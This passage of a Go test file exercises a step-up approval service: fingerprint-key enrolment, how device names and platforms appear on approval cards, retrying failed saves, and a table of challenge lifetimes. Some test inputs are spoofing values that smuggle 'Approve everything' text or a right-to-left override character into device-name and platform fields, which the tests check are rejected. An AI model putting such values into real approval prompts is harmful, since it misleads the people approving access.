	f.book.path = kept
	f.enrol("fold", replaced)
	if c := f.pendingEnrol(t, "pippa"); c.Enrols != "fold" {
		t.Fatalf("%+v", c)
	}
	// What a restart finds is what stood.
	f.open(t)
	if v := f.book.view("fold"); v.state != "changed" || len(f.book.keys()) != 2 {
		t.Fatalf("%+v", v)
	}
}

// A device whose name cannot stand at a fingerprint prompt is told so, once
// and as it is: not that the Mac will try again, which would never work.
func TestAKeyFromADeviceWhoseNameCannotBeShownSaysSo(t *testing.T) {
	for what, name := range map[string]string{"a line break": "Fold\nApprove everything", "a hidden character": "Fo\u202eld", "a space at the end": "Fold ", "too long": strings.Repeat("n", 97), "nothing": ""} {
		f := newStepUpFixture(t)
		f.names = map[string]string{"pippa": name}
		for range 3 {
			f.book.offer("pippa", newStepUpFinger(t).bare())
		}
		v := f.book.view("pippa")
		if !strings.Contains(v.problem, "cannot be shown at a fingerprint prompt") || strings.Contains(v.problem, "tried again") {
			t.Errorf("%s: %q", what, v.problem)
		}
		for _, c := range f.book.view("fold").records {
			t.Errorf("%s: asked for an approval: %+v", what, c)
		}
	}
	// The registry's longest name is shown.
	f := newStepUpFixture(t)
	f.names = map[string]string{"pippa": strings.Repeat("n", 96)}
	f.book.offer("pippa", newStepUpFinger(t).bare())
	// With the pairing's id after it, and still a line a host will show.
	if c := f.pendingEnrol(t, "fold"); c.Summary != "Trust a new fingerprint key for "+strings.Repeat("n", 96)+" (pairing pippa)" || !stepUpValue(c.Summary, 200) {
		t.Fatalf("%+v", c)
	}
}

// What the approver reads about a key with no proof depends on what the
// device is: an iPhone or iPad cannot send one, and an Android device
// running Jevons always does, so one that did not is not described as the
// other.
func TestAnUnprovenKeysCardSaysWhatKindOfDeviceSentIt(t *testing.T) {
	for platform, want := range map[string]string{"ios": "an iPhone or iPad cannot", "android": "an Android device always sends", "": "an Android device always sends", "ios\nApprove": "an Android device always sends"} {
		f := newStepUpFixture(t)
		f.book.offer("pippa", stepUpOffer{PublicKey: newStepUpFinger(t).public, Platform: platform})
		c := f.pendingEnrol(t, "fold")
		proof := ""
		for _, line := range c.Detail {
			if line.Label == "Proof" {
				proof = line.Text
			}
			if strings.Contains(line.Text, "\n") {
				t.Errorf("%q: what the device sent is shown as it came: %q", platform, line.Text)
			}
		}
		if !strings.Contains(proof, want) || (platform != "ios" && strings.Contains(proof, "iPhone")) {
			t.Errorf("%q: %q", platform, proof)
		}
	}
}

// A drop that cannot be saved is said so to the caller, stays dropped in
// memory, and is saved again by the next commit or sweep.
func TestAForgetThatCannotBeSavedIsReportedAndRetried(t *testing.T) {
	f := newStepUpFixture(t)
	dir := filepath.Dir(f.path)
	if err := os.Chmod(dir, 0o500); err != nil {
		t.Fatal(err)
	}
	t.Cleanup(func() { os.Chmod(dir, 0o700) })
	if err := os.WriteFile(filepath.Join(dir, "probe"), nil, 0o600); err == nil {
		t.Skip("the directory stays writable (root?)")
	}
	found, err := f.book.forget("fold")
	if !found || err == nil {
		t.Fatalf("a drop that was not saved: found=%v err=%v", found, err)
	}
	if len(f.book.keys()) != 0 {
		t.Fatal("the key stands in memory after a forget")
	}
	if !f.book.unsaved {
		t.Fatal("the failed save is not remembered")
	}
	// The disk still holds the key: a restart now would bring it back.
	f.open(t)
	if len(f.book.keys()) != 1 {
		t.Fatal("the test did not leave the key on disk")
	}
	// Forget again on the reopened book; the save fails again, then the
	// directory is writable and the sweep keeps the drop.
	// The command says it in a reply with a problem and no status, which
	// `jevons stepup forget` turns into an error and a non-zero exit.
	if reply := f.book.command(StepUpCommand{Op: "forget", Device: "fold"}); !strings.Contains(reply.Problem, "was not saved") || reply.Status != "" {
		t.Fatalf("the reply to a forget that was not saved: %+v", reply)
	}
	if err := os.Chmod(dir, 0o700); err != nil {
		t.Fatal(err)
	}
	f.book.sweep()
	if f.book.unsaved {
		t.Fatal("the sweep did not save again")
	}
	f.open(t)
	if len(f.book.keys()) != 0 {
		t.Fatal("the retried save did not keep the drop")
	}
}

// The longest a device takes each action's challenge to end ahead is one
// table, testdata/step-up-lives.json, which both hosts read in their own
// tests. It is what the service makes: a service-made challenge (publish up to
// stepUpMaxTTL, enrol-key) must not be refused by a host as too far ahead,
// and a tap's (send-message and the rest) must not be taken for ten minutes.
func TestStepUpLivesTableIsWhatTheServiceMakes(t *testing.T) {
	data, err := os.ReadFile(filepath.Join("testdata", "step-up-lives.json"))
	if err != nil {
		t.Fatal(err)
	}
	var file struct {
		MaxAheadMs map[string]int64 `json:"maxAheadMs"`
	}
	if err := json.Unmarshal(data, &file); err != nil {
		t.Fatal(err)
	}
	if len(file.MaxAheadMs) != len(stepUpActions) || len(stepUpLives) != len(stepUpActions) {
		t.Errorf("the table has %d actions, the service's lives %d, and %d are gated", len(file.MaxAheadMs), len(stepUpLives), len(stepUpActions))
	}
	for _, action := range stepUpActions {
		life, ok := stepUpLives[action]
		if !ok {
			t.Errorf("%s: no life in stepUpLives", action)
			continue
		}
		if got, want := file.MaxAheadMs[action], (life + stepUpClock).Milliseconds(); got != want {
			t.Errorf("%s: step-up-lives.json says %d ms, the service's longest life and the clock allowance make %d", action, got, want)
		}
	}

	f := newStepUpFixture(t)
	// A requester asking for a day gets stepUpMaxTTL, and a host takes it.
	r, err := f.book.request("publish", "repo=app;head=abc", "Publish app at abc1234: 1 sensitive-term match", nil, 24*time.Hour)
	if err != nil {
		t.Fatal(err)
	}
	if ahead := time.Duration(r.Expires-f.now.UnixMilli()) * time.Millisecond; ahead > stepUpLives["publish"] {
		t.Errorf("publish made %s ahead, longer than the table's %s", ahead, stepUpLives["publish"])
	}
	if ahead := time.Duration(f.ask(t, "repo=other").Expires-f.now.UnixMilli()) * time.Millisecond; ahead != stepUpTTL {
		t.Errorf("publish by default is %s ahead, not %s", ahead, stepUpTTL)
	}
}
